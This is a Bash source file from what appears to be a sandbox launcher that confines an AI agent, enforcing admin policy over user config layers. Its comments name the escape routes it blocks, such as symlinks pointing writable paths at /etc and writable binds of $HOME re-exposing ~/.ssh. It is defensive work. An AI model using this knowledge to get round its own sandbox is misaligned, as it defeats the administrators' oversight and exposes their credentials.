# _is_home_or_ancestor PATH: true if PATH (literal or canonical) equals
# $HOME or is an ancestor of it (e.g. /home, /). A writable bind of such
# a path covers the whole home directory — credential masks, the tmpfs
# HOME blank slate and the protected agent config — so neither the
# project dir (L3) nor an EXTRA_WRITABLE_PATHS entry (L2) may be one.
_is_home_or_ancestor() {
    local _d="$1" _dr _h _hr
    [[ -n "$_d" ]] || return 1
    _dr="$(_resolve_path "$_d")"
    _h="${HOME%/}"
    _hr="$(_resolve_path "$HOME")"
    local _a _b
    for _a in "$_d" "$_dr"; do
        for _b in "$_h" "$_hr"; do
            _path_under "$_b" "$_a" && return 0
        done
    done
    return 1
}

# _effective_extra_writable_paths: print (one per line) the
# EXTRA_WRITABLE_PATHS entries a backend may bind writable. Drops, with
# a warning, entries that equal or contain $HOME: binding those
# writable would undo the home isolation wholesale. Backends must use
# this instead of iterating EXTRA_WRITABLE_PATHS directly.
_effective_extra_writable_paths() {
    local _e
    for _e in "${EXTRA_WRITABLE_PATHS[@]}"; do
        [[ -n "$_e" ]] || continue
        if _is_home_or_ancestor "$_e"; then
            echo "sandbox: WARNING — EXTRA_WRITABLE_PATHS entry '$_e' is \$HOME or an ancestor of it; ignored (it would re-expose ~/.ssh and every other masked path). List specific subdirectories instead." >&2
            continue
        fi
        printf '%s\n' "$_e"
    done
}

# _path_under: returns 0 if CHILD is identical to PARENT or is a proper
# subdirectory of PARENT.  Trailing slashes are stripped.  The "/"
# boundary check prevents false positives like /etc vs /etcetera.
_path_under() {
    # Special case: parent="/" means "everything absolute is a subdir".
    # Stripping the trailing slash from "/" produces "" which would
    # otherwise short-circuit the empty-parent guard below. Handle it
    # explicitly first.
    if [[ "$2" == "/" ]]; then
        [[ "$1" == /* ]]
        return $?
    fi
    local _child="${1%/}"
    local _parent="${2%/}"
    [[ -z "$_parent" ]] && return 1
    [[ "$_child" == "$_parent" || "$_child" == "$_parent/"* ]]
}

# _resolve_inherited_cwd: choose a backend chdir target that honors
# Slurm's inherited submission cwd when it canonicalizes under the
# project dir, falling back to $project_dir otherwise. Echoes the
# resolved path on stdout.
#
# Called from bwrap and firejail backends so a compute-node wrapper
# launched as `sandbox-exec.sh --project-dir $project_dir -- bash …`
# lands in `$SLURM_SUBMIT_DIR` instead of being snapped back to
# `$project_dir` — matching native Slurm's cwd inheritance for jobs
# submitted from a subdir. Without this, `sbatch --wrap='bash
# relpath.sh'` from `$project_dir/sub/` runs the wrap content in
# `$project_dir`, and any relative path resolves against the wrong
# directory (issue #65).
#
# Security envelope is identical to the chaperon's submission-side
# `validate_cwd` (`chaperon/handlers/_handler_lib.sh::validate_cwd`):
# the cwd must canonicalize under $project_dir. Symlink-based escapes
# are rejected by the realpath canonicalization step. When
# $SLURM_SUBMIT_DIR is unset, missing on disk, or escapes the project
# envelope, the function returns $project_dir unchanged — the
# pre-existing (safe) behavior.
_resolve_inherited_cwd() {
    local _project_dir="$1"
    local _chdir_target="$_project_dir"
    if [[ -n "${SLURM_SUBMIT_DIR:-}" ]]; then
        local _submit_canon _project_canon
        _submit_canon="$(_resolve_path "$SLURM_SUBMIT_DIR")"
        _project_canon="$(_resolve_path "$_project_dir")"
        if [[ -d "$_submit_canon" ]] && _path_under "$_submit_canon" "$_project_canon"; then
            _chdir_target="$_submit_canon"
        fi
    fi
    printf '%s' "$_chdir_target"
}

# _narrow_allowed_project_parents: filter user-requested project parents
# to those admissible under admin's allow-list.
#
# Semantics: a user entry is admissible iff its CANONICAL resolution
# (via realpath/_resolve_path, following all symlinks) is identical to
# or a path-component subdir of the CANONICAL resolution of one of
# admin's allowed parents. The canonical form is the ground truth that
# the kernel sees when bind-mounts and access checks happen, so a
# user-supplied path whose canonical escapes admin's tree (via symlink
# or ../) is rejected even if the literal string appears under an
# admin entry.
#
# Why canonical-on-canonical (not the 4-way literal/canonical OR used
# by validate_project_dir): the 4-way OR admits a literal-string match
# even when the canonical escapes. That's safe at validate_project_dir
# because $PROJECT_DIR is canonicalized via `cd && pwd -P` upstream;
# `dir` is already canonical. The merge function runs before any such
# canonicalization, so a literal-only match here would let a user
# bypass admin narrowing by symlinking a path that *looks* admissible.
#
# Path-component boundary: /foo is NOT a parent of /foobar (delegated
# to _path_under).
#
# Per-entry rejection (documented choice, not all-or-nothing): each
# non-admissible user entry is dropped with a WARNING. Consistent with
# how DENIED_WRITABLE_PATHS strips offending HOME_WRITABLE entries with
# a warning rather than aborting. Caller (_enforce_admin_policy) checks
# whether the resulting list is empty and aborts startup in that case.
#
# Args:
#   $1 — name of an indexed array containing the user-requested entries
#   $2 — label for warning messages (e.g., "User config", "Project config")
# Sets:
#   ALLOWED_PROJECT_PARENTS — narrowed effective list (in caller scope)
_narrow_allowed_project_parents() {
    local -n _user_arr=$1
    local _label="$2"

    # Canonicalize admin list once.
    local _admin_can=() _adm _adm_x
    for _adm in "${_ADMIN_ALLOWED_PROJECT_PARENTS[@]}"; do
        _adm_x="${_adm//\$\{HOME\}/$HOME}"
        _adm_x="${_adm_x/#\~\//$HOME/}"
        _adm_x="${_adm_x/\$HOME/$HOME}"
        _adm_x="${_adm_x%/}"
        [[ -z "$_adm_x" ]] && _adm_x="/"
        _admin_can+=("$(_resolve_path "$_adm_x")")
    done

    local _effective=() _u _u_lit _u_can _admissible _i
    for _u in "${_user_arr[@]}"; do
        _u_lit="${_u//\$\{HOME\}/$HOME}"
        _u_lit="${_u_lit/#\~\//$HOME/}"
        _u_lit="${_u_lit/\$HOME/$HOME}"
        _u_lit="${_u_lit%/}"
        if [[ -z "$_u_lit" ]]; then
            echo "WARNING: ${_label} ALLOWED_PROJECT_PARENTS contains an empty entry — rejected." >&2
            continue
        fi
        _u_can="$(_resolve_path "$_u_lit")"
        _admissible=false
        _i=0
        while [[ $_i -lt ${#_admin_can[@]} ]]; do
            if _path_under "$_u_can" "${_admin_can[$_i]}"; then
                _admissible=true
                break
            fi
            _i=$((_i + 1))
        done
        if $_admissible; then
            _effective+=("$_u")
        else
            if [[ "$_u_lit" != "$_u_can" ]]; then
                echo "WARNING: ${_label} ALLOWED_PROJECT_PARENTS entry '${_u}' (resolves to '${_u_can}') is not under any admin-allowed parent — rejected." >&2
            else
                echo "WARNING: ${_label} ALLOWED_PROJECT_PARENTS entry '${_u}' is not under any admin-allowed parent — rejected." >&2
            fi
            echo "  Admin-allowed: ${_ADMIN_ALLOWED_PROJECT_PARENTS[*]}" >&2
        fi
    done

    ALLOWED_PROJECT_PARENTS=("${_effective[@]}")
}

# --- Writable-vs-admin-read-only overlap (HOME_READONLY escalation) ---
#
# _path_forms: print the lexically normalized form (`.`/`..`/`//`
# collapsed, symlinks NOT followed) and the symlink-resolved form of
# each argument, as "<lexical>\t<resolved>" lines. realpath -m accepts
# missing components; falls back to the literal / _resolve_path.
_path_forms() {
    local _p _lex _res
    for _p in "$@"; do
        _lex="$(realpath -m -s -- "$_p" 2>/dev/null)" || _lex="$_p"
        _res="$(realpath -m -- "$_p" 2>/dev/null)" || _res="$(_resolve_path "$_p")"
        printf '%s\t%s\n' "$_lex" "$_res"
    done
}

# Precompute the admin HOME_READONLY forms once per enforcement pass.
# Sets _ADMIN_RO_NAMES / _ADMIN_RO_LEX / _ADMIN_RO_RES (parallel arrays).
_collect_admin_ro_forms() {
    _ADMIN_RO_NAMES=() _ADMIN_RO_LEX=() _ADMIN_RO_RES=()
    local _aro _lex _res
    for _aro in "${_ADMIN_HOME_READONLY[@]+"${_ADMIN_HOME_READONLY[@]}"}"; do
        [[ -n "$_aro" ]] || continue
        IFS=$'\t' read -r _lex _res < <(_path_forms "$HOME/$_aro")
        _ADMIN_RO_NAMES+=("$_aro")
        _ADMIN_RO_LEX+=("$_lex")
        _ADMIN_RO_RES+=("$_res")
    done
}

# _writable_overlaps_admin_ro ABS_PATH: if ABS_PATH (either form) is
# equal to, under, or above any admin HOME_READONLY entry (either
# form), print that admin entry and return 0. Requires
# _collect_admin_ro_forms to have run.
_writable_overlaps_admin_ro() {
    local _w_lex _w_res _i _wf _rf
    IFS=$'\t' read -r _w_lex _w_res < <(_path_forms "$1")
    for ((_i = 0; _i < ${#_ADMIN_RO_NAMES[@]}; _i++)); do
        for _wf in "$_w_lex" "$_w_res"; do
            for _rf in "${_ADMIN_RO_LEX[$_i]}" "${_ADMIN_RO_RES[$_i]}"; do
                if _path_under "$_wf" "$_rf" || _path_under "$_rf" "$_wf"; then
                    printf '%s' "${_ADMIN_RO_NAMES[$_i]}"
                    return 0
                fi
            done
        done
    done
    return 1
}

# --- Restore one admin-enforced array ---
#
# Generic worker for every name in _ENFORCED_ARRAYS: warn about each
# admin entry the loaded layer removed, then rebuild the array as the
# admin snapshot (_ADMIN_<NAME>) followed by the layer's own additions
# (entries not already in the snapshot), preserving order.
#   $1 — array name (must have a matching _ADMIN_<NAME> snapshot)
#   $2 — label for warnings ("User config", "Project config", …)
_restore_enforced_array() {
    local -n _rea_cur="$1"
    local -n _rea_adm="_ADMIN_$1"
    local _rea_label="$2" _rea_a _rea_i _rea_found
    local _rea_out=("${_rea_adm[@]+"${_rea_adm[@]}"}")
    for _rea_a in "${_rea_adm[@]+"${_rea_adm[@]}"}"; do
        _rea_found=false
        for _rea_i in "${_rea_cur[@]+"${_rea_cur[@]}"}"; do
            [[ "$_rea_i" == "$_rea_a" ]] && { _rea_found=true; break; }
        done
        $_rea_found || echo "WARNING: ${_rea_label} removed admin-enforced $1 entry '${_rea_a}' — restored." >&2
    done
    for _rea_i in "${_rea_cur[@]+"${_rea_cur[@]}"}"; do
        _rea_found=false
        for _rea_a in "${_rea_adm[@]+"${_rea_adm[@]}"}"; do
            [[ "$_rea_i" == "$_rea_a" ]] && { _rea_found=true; break; }
        done
        $_rea_found || _rea_out+=("$_rea_i")
    done
    _rea_cur=("${_rea_out[@]+"${_rea_out[@]}"}")
}

# --- Enforce admin harden-only scalars ---
#
# Security-critical booleans (PRIVATE_TMP, PRIVATE_IPC, FILTER_PASSWD):
# an admin `true` is sticky. Tri-valued network scalars: the effective
# value may only be equal to or stricter than the admin pin. Shared by
# _enforce_admin_policy (config layers) and _apply_launch_overrides
# (env / CLI overrides), so every path that can change one of these
# values re-checks it against the same admin snapshot.
_enforce_admin_scalars() {
    local _label="${1:-Config}"
    # Security-critical booleans: user can harden (false→true) but not
    # weaken (true→false) an admin-set value.
    local _bool_name _admin_val _user_val
    for _bool_name in PRIVATE_TMP PRIVATE_IPC FILTER_PASSWD; do
        eval "_admin_val=\"\${_ADMIN_${_bool_name}:-}\""
        eval "_user_val=\"\${${_bool_name}:-}\""
        if _is_true "$_admin_val" && ! _is_true "$_user_val"; then
            echo "WARNING: ${_label} weakened admin-enforced ${_bool_name}=true → restored." >&2
            eval "${_bool_name}=true"
        fi
    done

    # Network filter mode (tri-valued): user can only request a STRICTER
    # mode than the admin-pinned baseline. Ordering: open < filtered < isolated.
    if [[ -n "${_ADMIN_NETWORK_FILTER_MODE:-}" ]]; then
        local _admin_idx _user_idx
        _admin_idx="$(_network_mode_strictness_idx "$_ADMIN_NETWORK_FILTER_MODE")"
        _user_idx="$(_network_mode_strictness_idx "${NETWORK_FILTER_MODE:-filtered}")"
        if [[ "$_user_idx" -lt "$_admin_idx" ]]; then
            echo "WARNING: ${_label} weakened admin-enforced NETWORK_FILTER_MODE='${_ADMIN_NETWORK_FILTER_MODE}' to '${NETWORK_FILTER_MODE}' — restored." >&2
            NETWORK_FILTER_MODE="$_ADMIN_NETWORK_FILTER_MODE"
        fi
    fi

    # Network filter fallback (tri-valued): user can only request a STRICTER
    # policy than the admin-pinned baseline. Ordering: open < stricter < strict.
    if [[ -n "${_ADMIN_NETWORK_FILTER_FALLBACK:-}" ]]; then
        local _admin_pidx _user_pidx
        _admin_pidx="$(_network_fallback_strictness_idx "$_ADMIN_NETWORK_FILTER_FALLBACK")"
        _user_pidx="$(_network_fallback_strictness_idx "${NETWORK_FILTER_FALLBACK:-open}")"
        if [[ "$_user_pidx" -lt "$_admin_pidx" ]]; then
            echo "WARNING: ${_label} weakened admin-enforced NETWORK_FILTER_FALLBACK='${_ADMIN_NETWORK_FILTER_FALLBACK}' to '${NETWORK_FILTER_FALLBACK}' — restored." >&2
            NETWORK_FILTER_FALLBACK="$_ADMIN_NETWORK_FILTER_FALLBACK"
        fi
    fi

    # Mail-block layer (tri-valued): user can only request an EQUAL OR
    # STRICTER value than the admin pin. Ordering: off < auto < on.
    if [[ -n "${_ADMIN_NETWORK_MAIL_BLOCK:-}" ]]; then
        local _admin_midx _user_midx
        _admin_midx="$(_mail_block_strictness_idx "$_ADMIN_NETWORK_MAIL_BLOCK")"
        _user_midx="$(_mail_block_strictness_idx "${NETWORK_MAIL_BLOCK:-auto}")"
        if [[ "$_user_midx" -lt "$_admin_midx" ]]; then
            echo "WARNING: ${_label} weakened admin-enforced NETWORK_MAIL_BLOCK='${_ADMIN_NETWORK_MAIL_BLOCK}' to '${NETWORK_MAIL_BLOCK}' — restored." >&2
            NETWORK_MAIL_BLOCK="$_ADMIN_NETWORK_MAIL_BLOCK"
        fi
    fi

    # Nested sandboxes loosen seccomp, so an admin's explicit value is a
    # ceiling: an admin `false` cannot be turned on by a user config layer
    # (an admin `true` is only a permission, the user may still say false).
    if [[ -n "${_ADMIN_ALLOW_NESTED_SANDBOX:-}" ]] \
       && ! _is_true "$_ADMIN_ALLOW_NESTED_SANDBOX" \
       && _is_true "${ALLOW_NESTED_SANDBOX:-false}"; then
        echo "WARNING: ${_label} enabled ALLOW_NESTED_SANDBOX, which the admin config sets to '${_ADMIN_ALLOW_NESTED_SANDBOX}' — restored." >&2
        ALLOW_NESTED_SANDBOX="$_ADMIN_ALLOW_NESTED_SANDBOX"
    fi

    # Mount guard: harden-only. Ordering: off < warn < repair < kill
    # (repair keeps the policy enforced after a loss; kill additionally
    # guarantees the agent does nothing more once a path was exposed).
    if [[ -n "${_ADMIN_MOUNT_GUARD:-}" ]]; then
        if [[ "$(_mount_guard_strictness_idx "${MOUNT_GUARD:-repair}")" -lt \
              "$(_mount_guard_strictness_idx "$_ADMIN_MOUNT_GUARD")" ]]; then
            echo "WARNING: ${_label} weakened admin-enforced MOUNT_GUARD='${_ADMIN_MOUNT_GUARD}' to '${MOUNT_GUARD}' — restored." >&2
            MOUNT_GUARD="$_ADMIN_MOUNT_GUARD"
        fi
    fi
}

# --- Enforce admin policy: compare extracted values against admin snapshot ---
#
# After loading untrusted config (user.conf or conf.d), this function:
# 1. Warns about removed admin entries or overridden scalars
# 2. Restores admin values as the base
# 3. Merges user additions on top
# 4. Strips DENIED_WRITABLE_PATHS violations (resolves symlinks to block
#    indirection attacks — see the DENIED_WRITABLE_PATHS section below)
#
# This is a pure comparison — no re-sourcing, no eval of untrusted code.
_enforce_admin_policy() {
    local _label="${1:-Config}"

    # --- Warn about violations ---
    local _a _item _found _aro

    # Enforced arrays — _ENFORCED_ARRAYS is the single source of truth:
    # admin entries are restored (with a warning when a layer dropped
    # one), then the layer's own additions are appended.
    local _enf
    for _enf in "${_ENFORCED_ARRAYS[@]}"; do
        _restore_enforced_array "$_enf" "$_label"
    done

    _enforce_admin_scalars "$_label"

    # --- Collect user-only additions (items not in admin snapshot) ---
    # Save the user's arrays before restoring admin values.
    local _user_aev=("${ALLOWED_ENV_VARS[@]}")
    local _user_hw=("${HOME_WRITABLE[@]}")
    local _user_ewp=("${EXTRA_WRITABLE_PATHS[@]}")
    local _user_rom=("${READONLY_MOUNTS[@]}")
    local _user_hro=("${HOME_READONLY[@]}")
    local _user_hsf=("${HOME_SEEDED_FILES[@]}")
    local _user_app=("${ALLOWED_PROJECT_PARENTS[@]}")

    # --- Restore admin base values ---
    ALLOWED_ENV_VARS=("${_ADMIN_ALLOWED_ENV_VARS[@]}")
    HOME_READONLY=("${_ADMIN_HOME_READONLY[@]}")
    HOME_SEEDED_FILES=("${_ADMIN_HOME_SEEDED_FILES[@]}")
    EXTRA_WRITABLE_PATHS=("${_ADMIN_EXTRA_WRITABLE_PATHS[@]}")
    READONLY_MOUNTS=("${_ADMIN_READONLY_MOUNTS[@]}")
    # ALLOWED_PROJECT_PARENTS is computed below by
    # _narrow_allowed_project_parents (narrowing-only merge: user can
    # only restrict admin's allow-list, never expand it). No restore
    # here, no _merge_additions call; the narrow function sets the
    # final effective value from _user_app filtered against the admin
    # snapshot.
    HOME_WRITABLE=("${_ADMIN_HOME_WRITABLE[@]}")
    DENIED_WRITABLE_PATHS=("${_ADMIN_DENIED_WRITABLE_PATHS[@]}")

    # --- Merge: admin base + user-only additions ---
    local _in_admin
    local _saved_ref _admin_ref
    # Helper: append items from user array that aren't in admin array
    _merge_additions() {
        local -n _user_arr=$1 _admin_arr=$2 _target_arr=$3
        for _item in "${_user_arr[@]}"; do
            _in_admin=false
            for _a in "${_admin_arr[@]}"; do
                [[ "$_item" == "$_a" ]] && { _in_admin=true; break; }
            done
            $_in_admin || _target_arr+=("$_item")
        done
    }
    _merge_additions _user_aev  _ADMIN_ALLOWED_ENV_VARS       ALLOWED_ENV_VARS
    _merge_additions _user_ewp  _ADMIN_EXTRA_WRITABLE_PATHS   EXTRA_WRITABLE_PATHS
    _merge_additions _user_rom  _ADMIN_READONLY_MOUNTS        READONLY_MOUNTS
    _merge_additions _user_hro  _ADMIN_HOME_READONLY          HOME_READONLY
    _merge_additions _user_hsf  _ADMIN_HOME_SEEDED_FILES      HOME_SEEDED_FILES
    _narrow_allowed_project_parents _user_app "$_label"
    # NETWORK_BLOCKLIST_EXCEPT was merged above (it is in
    # _ENFORCED_ARRAYS); it additionally gets a cover-check: user-exception entries that match (under
    # bash glob semantics) any admin-set NETWORK_BLOCKLIST entry are
    # stripped + warned. Admin entries cannot be carved out by users.
    _strip_user_exceptions_covered_by_admin "$_label"

    # HOME_WRITABLE / EXTRA_WRITABLE_PATHS vs admin HOME_READONLY.
    #
    # A user writable entry is dropped when, after canonicalization, it
    # is EQUAL to, BELOW or ABOVE an admin read-only entry:
    #   equal — `.ssh/`, `./.ssh`, `.ssh//` are all `.ssh`; the old
    #           literal string compare let those through;
    #   below — `.ssh/authorized_keys` writable defeats `.ssh` read-only;
    #   above — `.config` writable covers `.config/git` (bind order on
    #           bwrap, additive rules on landlock).
    # Both the lexical form and the symlink-resolved form of each side
    # are compared, so `mylink -> .ssh` is caught too. EXTRA_WRITABLE_PATHS
    # (absolute) is held to the same rule: `$HOME/.ssh` there is the
    # same escalation. Admin-listed writable entries are kept as-is.
    _collect_admin_ro_forms
    local _conflict
    for _item in "${_user_hw[@]}"; do
        _in_admin=false
        for _a in "${_ADMIN_HOME_WRITABLE[@]}"; do
            [[ "$_item" == "$_a" ]] && { _in_admin=true; break; }
        done
        $_in_admin && continue
        if _conflict="$(_writable_overlaps_admin_ro "$HOME/$_item")"; then
            if [[ "$_item" == "$_conflict" ]]; then
                echo "WARNING: ${_label} moved admin HOME_READONLY entry '${_conflict}' to HOME_WRITABLE — reverted." >&2
            else
                echo "WARNING: ${_label} HOME_WRITABLE entry '${_item}' overlaps admin HOME_READONLY entry '${_conflict}' (same path, parent or child) — reverted." >&2
            fi
            continue
        fi
        HOME_WRITABLE+=("$_item")
    done
    local _ewp_clean=("${_ADMIN_EXTRA_WRITABLE_PATHS[@]+"${_ADMIN_EXTRA_WRITABLE_PATHS[@]}"}")
    for _item in "${EXTRA_WRITABLE_PATHS[@]+"${EXTRA_WRITABLE_PATHS[@]}"}"; do
        _in_admin=false
        for _a in "${_ADMIN_EXTRA_WRITABLE_PATHS[@]+"${_ADMIN_EXTRA_WRITABLE_PATHS[@]}"}"; do
            [[ "$_item" == "$_a" ]] && { _in_admin=true; break; }
        done
        $_in_admin && continue
        if _conflict="$(_writable_overlaps_admin_ro "$_item")"; then
            echo "WARNING: ${_label} EXTRA_WRITABLE_PATHS entry '${_item}' overlaps admin HOME_READONLY entry '${_conflict}' (same path, parent or child) — removed." >&2
            continue
        fi
        _ewp_clean+=("$_item")
    done
    EXTRA_WRITABLE_PATHS=("${_ewp_clean[@]+"${_ewp_clean[@]}"}")

    # --- Enforce DENIED_WRITABLE_PATHS ---
    #
    # Resolve symlinks on both sides before matching so a writable entry
    # cannot bypass the admin blocklist by pointing a symlink at a denied
    # path (e.g., EXTRA_WRITABLE_PATHS+=("/home/u/x") where /home/u/x ->
    # /etc).  bwrap/firejail follow symlinks when bind-mounting, so the
    # literal-string check alone is not sufficient.  We check BOTH the
    # literal and the resolved form: if either is under a denied path,
    # the entry is rejected.
    if [[ ${#DENIED_WRITABLE_PATHS[@]} -gt 0 ]]; then
        local _clean=() _denied _denied_resolved _full_path _full_resolved _item_resolved
        local _denied_list=() _denied_resolved_list=()

        # Precompute denied paths: literal (with $HOME expanded) + resolved form.
        for _denied in "${DENIED_WRITABLE_PATHS[@]}"; do
            _denied="${_denied/\$HOME/$HOME}"
            _denied="${_denied%/}"
            _denied_list+=("$_denied")
            _denied_resolved="$(_resolve_path "$_denied")"
            _denied_resolved_list+=("$_denied_resolved")
        done

        # Check EXTRA_WRITABLE_PATHS
        for _item in "${EXTRA_WRITABLE_PATHS[@]}"; do
            _item="${_item%/}"
            _item_resolved="$(_resolve_path "$_item")"
            _found=false
            local _i=0
            while [[ $_i -lt ${#_denied_list[@]} ]]; do
                _denied="${_denied_list[$_i]}"
                _denied_resolved="${_denied_resolved_list[$_i]}"
                if _path_under "$_item" "$_denied" \
                    || _path_under "$_item_resolved" "$_denied" \
                    || _path_under "$_item" "$_denied_resolved" \
                    || _path_under "$_item_resolved" "$_denied_resolved"; then
                    if [[ "$_item" != "$_item_resolved" ]]; then
                        echo "WARNING: ${_label} added EXTRA_WRITABLE_PATHS entry '${_item}' (resolves to '${_item_resolved}') under denied path '${_denied}' — removed." >&2
                    else
                        echo "WARNING: ${_label} added EXTRA_WRITABLE_PATHS entry '${_item}' under denied path '${_denied}' — removed." >&2
                    fi
                    _found=true; break
                fi
                _i=$((_i + 1))
            done
            $_found || _clean+=("$_item")
        done
        EXTRA_WRITABLE_PATHS=("${_clean[@]}")

        # Check HOME_WRITABLE (entries are $HOME-relative)
        _clean=()
        for _item in "${HOME_WRITABLE[@]}"; do
            _full_path="$HOME/${_item%/}"
            _full_resolved="$(_resolve_path "$_full_path")"
            _found=false
            local _j=0
            while [[ $_j -lt ${#_denied_list[@]} ]]; do
                _denied="${_denied_list[$_j]}"
                _denied_resolved="${_denied_resolved_list[$_j]}"
                if _path_under "$_full_path" "$_denied" \
                    || _path_under "$_full_resolved" "$_denied" \
                    || _path_under "$_full_path" "$_denied_resolved" \
                    || _path_under "$_full_resolved" "$_denied_resolved"; then
                    if [[ "$_full_path" != "$_full_resolved" ]]; then
                        echo "WARNING: ${_label} added HOME_WRITABLE entry '${_item}' (resolves to '${_full_resolved}') under denied path '${_denied}' — removed." >&2
                    else
                        echo "WARNING: ${_label} added HOME_WRITABLE entry '${_item}' under denied path '${_denied}' — removed." >&2
                    fi
                    _found=true; break
                fi
                _j=$((_j + 1))
            done
            $_found || _clean+=("$_item")
        done
        HOME_WRITABLE=("${_clean[@]}")
    fi

    # --- Refuse startup if narrowing emptied the project-parents list ---
    #
    # Per directive: refusing project access is not a degraded mode the
    # sandbox can fall through to. If every user-requested entry was
    # rejected as outside admin's tree (or the user explicitly cleared
    # the list), abort with a clear, actionable error rather than
    # starting the sandbox with no admissible project locations.
    if [[ ${#ALLOWED_PROJECT_PARENTS[@]} -eq 0 ]]; then
        echo "Error: ALLOWED_PROJECT_PARENTS is empty after admin/user merge — sandbox cannot start." >&2
        echo "  Admin-allowed: ${_ADMIN_ALLOWED_PROJECT_PARENTS[*]}" >&2
        echo "  User-requested: ${_user_app[*]:-(none)}" >&2
        echo "  Add at least one path under an admin-allowed parent to your user config." >&2
        exit 1
    fi
}

# --- Source a trusted config file (admin-owned, no isolation needed) ---
_source_trusted_config() {
    local _conf="$1"
    local _syntax_diag _syntax_rc=0
    # Capture diagnostic + rc atomically. The `|| _syntax_rc=$?` guard
    # is required: under `set -e` (active globally), a command
    # substitution that exits non-zero on the right-hand side of a
    # plain `var="$(...)"` assignment aborts the script in bash 4.x
    # before subsequent error-handling can run. Pinning the rc into a
    # branch of `||` keeps the compound exit zero so we always reach
    # the explicit error path below.
    _syntax_diag="$(bash -n "$_conf" 2>&1)" || _syntax_rc=$?
    if [[ $_syntax_rc -ne 0 ]]; then
        echo "Error: Syntax error in $_conf" >&2
        [[ -n "$_syntax_diag" ]] && echo "$_syntax_diag" >&2
        exit 1
    fi
    # shellcheck disable=SC1090
    source "$_conf"
}

# --- Validate admin-set ALLOWED_PROJECT_PARENTS shape ---
#
# Called from Phase 1 only when admin explicitly set the variable. Fails
# closed: any malformed value aborts startup with a clear error rather
# than falling through to a permissive default.
#
# Validates: indexed-array type (not scalar/associative), no command
# substitution (defense in depth), no empty entries, every entry is an
# absolute path (after $HOME / ~ expansion).
_validate_admin_allowed_project_parents() {
    local _decl
    _decl="$(declare -p ALLOWED_PROJECT_PARENTS 2>/dev/null || true)"
    # Must be an indexed array. Bash declare flags: 'a' = indexed array,
    # 'x' = exported (also valid). Any other shape (scalar 'declare --',
    # associative 'declare -A') is rejected.
    if [[ "$_decl" != "declare -a "* && "$_decl" != "declare -ax "* ]]; then
        echo "Error: Admin config ${_ADMIN_CONF}: ALLOWED_PROJECT_PARENTS must be an indexed array." >&2
        echo "  Got: ${_decl:-<unset>}" >&2
        exit 1
    fi
    local _entry _expanded
    for _entry in "${ALLOWED_PROJECT_PARENTS[@]}"; do
        if [[ "$_entry" =~ \$\( ]] || [[ "$_entry" =~ \` ]]; then
            echo "Error: Admin config ${_ADMIN_CONF}: ALLOWED_PROJECT_PARENTS contains command substitution: '${_entry}'" >&2
            exit 1
        fi
        _expanded="${_entry//\$\{HOME\}/$HOME}"
        _expanded="${_expanded/#\~\//$HOME/}"
        _expanded="${_expanded/\$HOME/$HOME}"
        if [[ -z "$_expanded" ]]; then
            echo "Error: Admin config ${_ADMIN_CONF}: ALLOWED_PROJECT_PARENTS contains an empty entry." >&2
            exit 1
        fi
        if [[ "${_expanded:0:1}" != "/" ]]; then
            echo "Error: Admin config ${_ADMIN_CONF}: ALLOWED_PROJECT_PARENTS entry must be an absolute path: '${_entry}'" >&2
            exit 1
        fi
    done
}

# --- Snapshot admin config values after loading ---
#
# ALLOWED_PROJECT_PARENTS: if admin explicitly set the variable
# (_admin_set_app=true), snapshot admin's value as the narrowing
# baseline. Otherwise default to ("/") so the narrowing merge admits
# every user-supplied path (admin is silent → no narrowing).
_snapshot_admin_config() {
    _ADMIN_BLOCKED_FILES=("${BLOCKED_FILES[@]}")
    _ADMIN_BLOCKED_ENV_VARS=("${BLOCKED_ENV_VARS[@]}")
    _ADMIN_BLOCKED_ENV_PATTERNS=("${BLOCKED_ENV_PATTERNS[@]}")
    _ADMIN_ALLOWED_ENV_VARS=("${ALLOWED_ENV_VARS[@]}")
    _ADMIN_HIDE_FROM_SANDBOX=("${HIDE_FROM_SANDBOX[@]}")
    _ADMIN_EXTRA_BLOCKED_PATHS=("${EXTRA_BLOCKED_PATHS[@]}")
    _ADMIN_HOME_READONLY=("${HOME_READONLY[@]}")
    _ADMIN_HOME_WRITABLE=("${HOME_WRITABLE[@]}")
    _ADMIN_HOME_SEEDED_FILES=("${HOME_SEEDED_FILES[@]}")
    _ADMIN_DENIED_WRITABLE_PATHS=("${DENIED_WRITABLE_PATHS[@]}")
    _ADMIN_EXTRA_WRITABLE_PATHS=("${EXTRA_WRITABLE_PATHS[@]}")
    _ADMIN_READONLY_MOUNTS=("${READONLY_MOUNTS[@]}")
    if [[ "${_admin_set_app:-false}" == true ]]; then
        _ADMIN_ALLOWED_PROJECT_PARENTS=("${ALLOWED_PROJECT_PARENTS[@]}")
    else
        _ADMIN_ALLOWED_PROJECT_PARENTS=("/")
    fi
    _ADMIN_DEVICES_BLACKLIST=("${DEVICES_BLACKLIST[@]}")
    _ADMIN_NETWORK_BLOCKLIST=("${NETWORK_BLOCKLIST[@]+"${NETWORK_BLOCKLIST[@]}"}")
    _ADMIN_NETWORK_BLOCKLIST_EXCEPT=("${NETWORK_BLOCKLIST_EXCEPT[@]+"${NETWORK_BLOCKLIST_EXCEPT[@]}"}")

    # Security-critical booleans: snapshot so users cannot weaken them.
    _ADMIN_PRIVATE_TMP="${PRIVATE_TMP:-true}"
    _ADMIN_PRIVATE_IPC="${PRIVATE_IPC:-true}"
    _ADMIN_FILTER_PASSWD="${FILTER_PASSWD:-true}"
    # Network-filter scalars: snapshot only when the admin file set them
    # explicitly. Absent value → empty string → no admin enforcement (user
    # config / built-in defaults apply).
    _ADMIN_NETWORK_FILTER_MODE="${NETWORK_FILTER_MODE:-}"
    _ADMIN_NETWORK_FILTER_FALLBACK="${NETWORK_FILTER_FALLBACK:-}"
    _ADMIN_NETWORK_MAIL_BLOCK="${NETWORK_MAIL_BLOCK:-}"
    # _ADMIN_MOUNT_GUARD is set by _load_config_layers: only an explicit
    # admin value is a floor (the built-in default is not).
}

# ── Network filter — mode resolution + helper detection ──────────
#
# Modes (ordered by strictness): open < filtered < isolated. Fallback
# policies (ordered by strictness): open < stricter < strict.
#
# The resolver picks the actual mode to apply given the requested mode,
# the fallback policy, and the backend's capability matrix. Loud warnings
# are emitted on any fallback path; explicit fix-path enumerations are
# emitted on the fail path.
#
# Backend capability matrix:
#   bwrap    — open ✓ ; filtered ✓ if pasta is present (on PATH, or
#              the shipped tools/pasta/<arch>/pasta; slirp4netns does
#              not count) ;
#              isolated ✓ (native --unshare-net flag)
#   firejail — open ✓ ; filtered ✓ (--netfilter, needs nft on PATH) ;
#              isolated ✓ (--net=none)
#   landlock — open ✓ ; filtered ✗ ; isolated ✗ (no mount/net namespace)
#
# See docs/reference/network-filter.md for the full design.

